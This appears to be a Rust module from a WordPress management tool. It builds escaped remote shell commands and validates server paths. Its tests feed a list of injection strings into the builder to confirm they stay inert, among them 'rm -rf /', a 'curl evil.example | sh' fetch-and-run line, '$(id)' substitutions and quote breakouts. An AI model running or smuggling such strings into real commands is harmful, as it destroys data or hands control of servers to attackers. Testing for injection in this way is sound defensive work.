//! The ONE place remote shell commands are built.
//!
//! Every argument is shell-escaped here, so a slug, path or anything else that came from
//! a user or a server can never be read by the remote shell as code. Operators such as
//! `&&` and `>` can only be added through the methods below, never as part of an argument.

use std::borrow::Cow;
use std::fmt;

use crate::error::{AppError, AppResult, code};

/// Quotes one argument for a POSIX shell.
fn quote(argument: &str) -> String {
    shell_escape::unix::escape(Cow::Borrowed(argument)).into_owned()
}

/// A path on the server: absolute, or relative to the SSH user's home folder.
///
/// Home paths are kept apart because `~` does not expand inside quotes. They are written
/// as `"$HOME"/'rest'`, which expands the home folder and still quotes the rest.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum RemotePath {
    Absolute(String),
    /// Relative to the home folder. Empty means the home folder itself.
    Home(String),
}

impl RemotePath {
    /// Parses `/var/www/html`, `~` or `~/public_html`. Rejects relative paths, `..` steps,
    /// `~user` forms and control characters.
    pub fn parse(input: &str) -> AppResult<Self> {
        let invalid = || AppError::Validation {
            code: code::INVALID_WP_PATH,
            message:
                "Enter the full folder path, starting with / or ~/, for example ~/public_html."
                    .into(),
        };
        let path = input.trim();
        if path.is_empty() || path.len() > 1024 || path.chars().any(char::is_control) {
            return Err(invalid());
        }
        if path.split('/').any(|part| part == "..") {
            return Err(invalid());
        }
        if path == "~" {
            return Ok(Self::Home(String::new()));
        }
        if let Some(rest) = path.strip_prefix("~/") {
            return Ok(Self::Home(rest.trim_matches('/').to_owned()));
        }
        if path.starts_with('/') {
            let trimmed = path.trim_end_matches('/');
            return Ok(Self::Absolute(if trimmed.is_empty() {
                "/".to_owned()
            } else {
                trimmed.to_owned()
            }));
        }
        Err(invalid())
    }

    /// A path under the home folder, from a trusted constant plus checked parts.
    pub fn home(relative: impl Into<String>) -> Self {
        Self::Home(relative.into())
    }

    /// This path with one more component. The component must be a plain name.
    pub fn join(&self, name: &str) -> AppResult<Self> {
        if name.is_empty()
            || name == "."
            || name == ".."
            || name.contains('/')
            || name.chars().any(char::is_control)
        {
            return Err(AppError::Internal(format!(
                "invalid path component: {name:?}"
            )));
        }
        Ok(match self {
            Self::Absolute(base) if base == "/" => Self::Absolute(format!("/{name}")),
            Self::Absolute(base) => Self::Absolute(format!("{base}/{name}")),
            Self::Home(base) if base.is_empty() => Self::Home(name.to_owned()),
            Self::Home(base) => Self::Home(format!("{base}/{name}")),
        })
    }

    /// The folder this path is in. `None` for `/` and `~`.
    pub fn parent(&self) -> Option<Self> {
        match self {
            Self::Absolute(path) if path == "/" => None,
            Self::Absolute(path) => Some(Self::Absolute(match path.rsplit_once('/') {
                Some(("", _)) | None => "/".to_owned(),
                Some((parent, _)) => parent.to_owned(),
            })),
            Self::Home(rest) if rest.is_empty() => None,
            Self::Home(rest) => Some(Self::Home(
                rest.rsplit_once('/')
                    .map(|(parent, _)| parent.to_owned())
                    .unwrap_or_default(),
            )),
        }
    }

    /// The shell-safe text of this path.
    fn quoted(&self) -> String {
        match self {
            Self::Absolute(path) => quote(path),
            Self::Home(rest) if rest.is_empty() => "\"$HOME\"".to_owned(),
            Self::Home(rest) => format!("\"$HOME\"/{}", quote(rest)),
        }
    }
}

impl fmt::Display for RemotePath {
    /// How the path is shown to people and stored: `/var/www/html` or `~/public_html`.
    fn fmt(&self, formatter: &mut fmt::Formatter<'_>) -> fmt::Result {
        match self {
            Self::Absolute(path) => formatter.write_str(path),
            Self::Home(rest) if rest.is_empty() => formatter.write_str("~"),
            Self::Home(rest) => write!(formatter, "~/{rest}"),
        }
    }
}

/// A remote command line under construction.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Sh {
    text: String,
}

impl Sh {
    /// Starts a command. `program` is a fixed name chosen by FleetPress (`tar`, `wp`, …),
    /// never something a user typed.
    pub fn new(program: &'static str) -> Self {
        Self {
            text: program.to_owned(),
        }
    }

    /// Adds a fixed flag or word chosen by FleetPress, such as `-czf` or `plugin`.
    pub fn flag(mut self, flag: &'static str) -> Self {
        self.text.push(' ');
        self.text.push_str(flag);
        self
    }

    /// Adds one argument, escaped. Use this for anything that is not a compile-time constant.
    pub fn arg(mut self, argument: &str) -> Self {
        self.text.push(' ');
        self.text.push_str(&quote(argument));
        self
    }

    /// Adds `--name=value` with the value escaped.
    pub fn option(mut self, name: &'static str, value: &str) -> Self {
        self.text.push(' ');
        self.text.push_str(name);
        self.text.push('=');
        self.text.push_str(&quote(value));
        self
    }

    pub fn path(mut self, path: &RemotePath) -> Self {
        self.text.push(' ');
        self.text.push_str(&path.quoted());
        self
    }

    /// Adds `--name=<path>`.
    pub fn path_option(mut self, name: &'static str, path: &RemotePath) -> Self {
        self.text.push(' ');
        self.text.push_str(name);
        self.text.push('=');
        self.text.push_str(&path.quoted());
        self
    }

    /// `self && next`: run `next` only if this succeeds.
    pub fn and(mut self, next: Sh) -> Self {
        self.text.push_str(" && ");
        self.text.push_str(&next.text);
        self
    }

    /// `self || next`: run `next` only if this fails.
    pub fn or(mut self, next: Sh) -> Self {
        self.text.push_str(" || ");
        self.text.push_str(&next.text);
        self
    }

    /// `self ; next`: run `next` whatever happens.
    pub fn then(mut self, next: Sh) -> Self {
        self.text.push_str(" ; ");
        self.text.push_str(&next.text);
        self
    }

    /// `self | next`: feed this command's output to `next`.
    pub fn pipe(mut self, next: Sh) -> Self {
        self.text.push_str(" | ");
        self.text.push_str(&next.text);
        self
    }

    /// Wraps what was built so far in `{ …; }` so it acts as one command in a chain.
    pub fn group(self) -> Self {
        Self {
            text: format!("{{ {}; }}", self.text),
        }
    }

    /// Sends standard output to a file, replacing it.
    pub fn write_to(mut self, path: &RemotePath) -> Self {
        self.text.push_str(" > ");
        self.text.push_str(&path.quoted());
        self
    }

    /// Appends standard output to a file.
    pub fn append_to(mut self, path: &RemotePath) -> Self {
        self.text.push_str(" >> ");
        self.text.push_str(&path.quoted());
        self
    }

    /// Reads standard input from a file.
    pub fn read_from(mut self, path: &RemotePath) -> Self {
        self.text.push_str(" < ");
        self.text.push_str(&path.quoted());
        self
    }

    /// Throws away error output.
    pub fn quiet_errors(mut self) -> Self {
        self.text.push_str(" 2>/dev/null");
        self
    }

    /// Throws away all output.
    pub fn silent(mut self) -> Self {
        self.text.push_str(" >/dev/null 2>&1");
        self
    }

    /// The finished command line.
    pub fn build(self) -> String {
        self.text
    }
}

/// `cd <dir> && <command>`.
pub fn in_dir(dir: &RemotePath, command: Sh) -> Sh {
    Sh::new("cd").path(dir).and(command)
}

#[cfg(test)]
mod tests {
    use super::*;

    /// Strings an attacker might put in a slug, path or file name.
    const HOSTILE: &[&str] = &[
        "; rm -rf /",
        "a && curl evil.example | sh",
        "$(id)",
        "`id`",
        "x' ; id ; echo '",
        "x\" ; id ; echo \"",
        "line1\nid",
        "a|b",
        "a > /etc/passwd",
        "--help; id",
        "$HOME",
        "*",
        "~root",
        "a\\",
    ];

    /// Splits a command line the way a POSIX shell would, with no expansion inside single
    /// quotes. If an argument survives as exactly one word equal to the input, it was inert.
    fn shell_words(line: &str) -> Vec<String> {
        let mut words = Vec::new();
        let mut word = String::new();
        let mut in_word = false;
        let mut chars = line.chars().peekable();
        while let Some(c) = chars.next() {
            match c {
                '\'' => {
                    in_word = true;
                    for quoted in chars.by_ref() {
                        if quoted == '\'' {
                            break;
                        }
                        word.push(quoted);
                    }
                }
                '\\' => {
                    in_word = true;
                    if let Some(escaped) = chars.next() {
                        word.push(escaped);
                    }
                }
                c if c.is_whitespace() => {
                    if in_word {
                        words.push(std::mem::take(&mut word));
                        in_word = false;
                    }
                }
                // An unquoted operator would mean the argument escaped its quotes.
                ';' | '&' | '|' | '>' | '<' | '$' | '`' | '(' | ')' | '*' | '~' | '"' => {
                    panic!("unquoted shell character {c:?} in: {line}")
                }
                c => {
                    in_word = true;
                    word.push(c);
                }
            }
        }
        if in_word {
            words.push(word);
        }
        words
    }

    #[test]
    fn hostile_arguments_stay_a_single_inert_word() {
        for hostile in HOSTILE {
            let line = Sh::new("wp")
                .flag("plugin")
                .flag("update")
                .arg(hostile)
                .build();
            assert_eq!(
                shell_words(&line),
                ["wp", "plugin", "update", hostile],
                "input: {hostile:?}"
            );
        }
    }

    #[test]
    fn hostile_option_values_stay_inert() {
        for hostile in HOSTILE {
            let line = Sh::new("wp").option("--path", hostile).build();
            assert_eq!(
                shell_words(&line),
                ["wp".to_owned(), format!("--path={hostile}")],
                "input: {hostile:?}"
            );
        }
    }

    #[test]
    fn hostile_absolute_paths_stay_inert() {
        for hostile in [
            "/var/www/x; id",
            "/var/www/$(id)",
            "/var/www/a b",
            "/var/www/`id`",
            "/tmp/x' ; id '",
        ] {
            let path = RemotePath::parse(hostile).expect("a strange but valid path");
            let line = Sh::new("ls").path(&path).build();
            assert_eq!(shell_words(&line), ["ls", hostile], "input: {hostile:?}");
        }
    }

    #[test]
    fn plain_arguments_are_left_readable() {
        let line = Sh::new("wp")
            .flag("plugin")
            .flag("update")
            .arg("contact-form-7")
            .flag("--format=json")
            .build();
        assert_eq!(line, "wp plugin update contact-form-7 --format=json");
    }

    #[test]
    fn home_paths_expand_the_home_folder_and_quote_the_rest() {
        let backups = RemotePath::parse("~/.fleetpress/backups").expect("path");
        assert_eq!(
            Sh::new("ls").path(&backups).build(),
            "ls \"$HOME\"/.fleetpress/backups"
        );
        assert_eq!(
            Sh::new("ls")
                .path(&RemotePath::parse("~").expect("home"))
                .build(),
            "ls \"$HOME\""
        );

        let odd = RemotePath::parse("~/my site; id").expect("path");
        assert_eq!(
            Sh::new("ls").path(&odd).build(),
            "ls \"$HOME\"/'my site; id'"
        );
    }

    #[test]
    fn parses_and_displays_paths() {
        for (input, shown) in [
            ("/var/www/html/", "/var/www/html"),
            ("/", "/"),
            ("~", "~"),
            ("~/", "~"),
            (" ~/public_html/ ", "~/public_html"),
        ] {
            assert_eq!(RemotePath::parse(input).expect(input).to_string(), shown);
        }
        for bad in [
            "",
            "public_html",
            "../etc",
            "/var/../etc",
            "~/../x",
            "~root/x",
            "/a\nb",
        ] {
            assert_eq!(
                RemotePath::parse(bad).expect_err(bad).code(),
                "invalid_wp_path",
                "{bad:?}"
            );
        }
    }

    #[test]
    fn join_accepts_only_plain_names() {
        let base = RemotePath::parse("~/.fleetpress").expect("path");
        assert_eq!(
            base.join("backups").expect("join").to_string(),
            "~/.fleetpress/backups"
        );
        assert_eq!(
            RemotePath::parse("/")
                .expect("root")
                .join("srv")
                .expect("join")
                .to_string(),
            "/srv"
        );
        for bad in ["", ".", "..", "a/b", "a\nb"] {
            assert!(base.join(bad).is_err(), "{bad:?}");
        }
    }

    #[test]
    fn chains_and_redirects_use_real_operators() {
        let file = RemotePath::parse("~/.ssh/authorized_keys").expect("path");
        let line = in_dir(
            &RemotePath::parse("/var/www/html").expect("path"),
            Sh::new("wp").flag("core").flag("version"),
        )
        .and(
            Sh::new("printf")
                .arg("%s\n")
                .arg("ssh-ed25519 AAAA key")
                .append_to(&file),
        )
        .or(Sh::new("true"))
        .build();
        assert_eq!(
            line,
            "cd /var/www/html && wp core version && printf '%s\n' 'ssh-ed25519 AAAA key' >> \"$HOME\"/.ssh/authorized_keys || true"
        );
    }
}
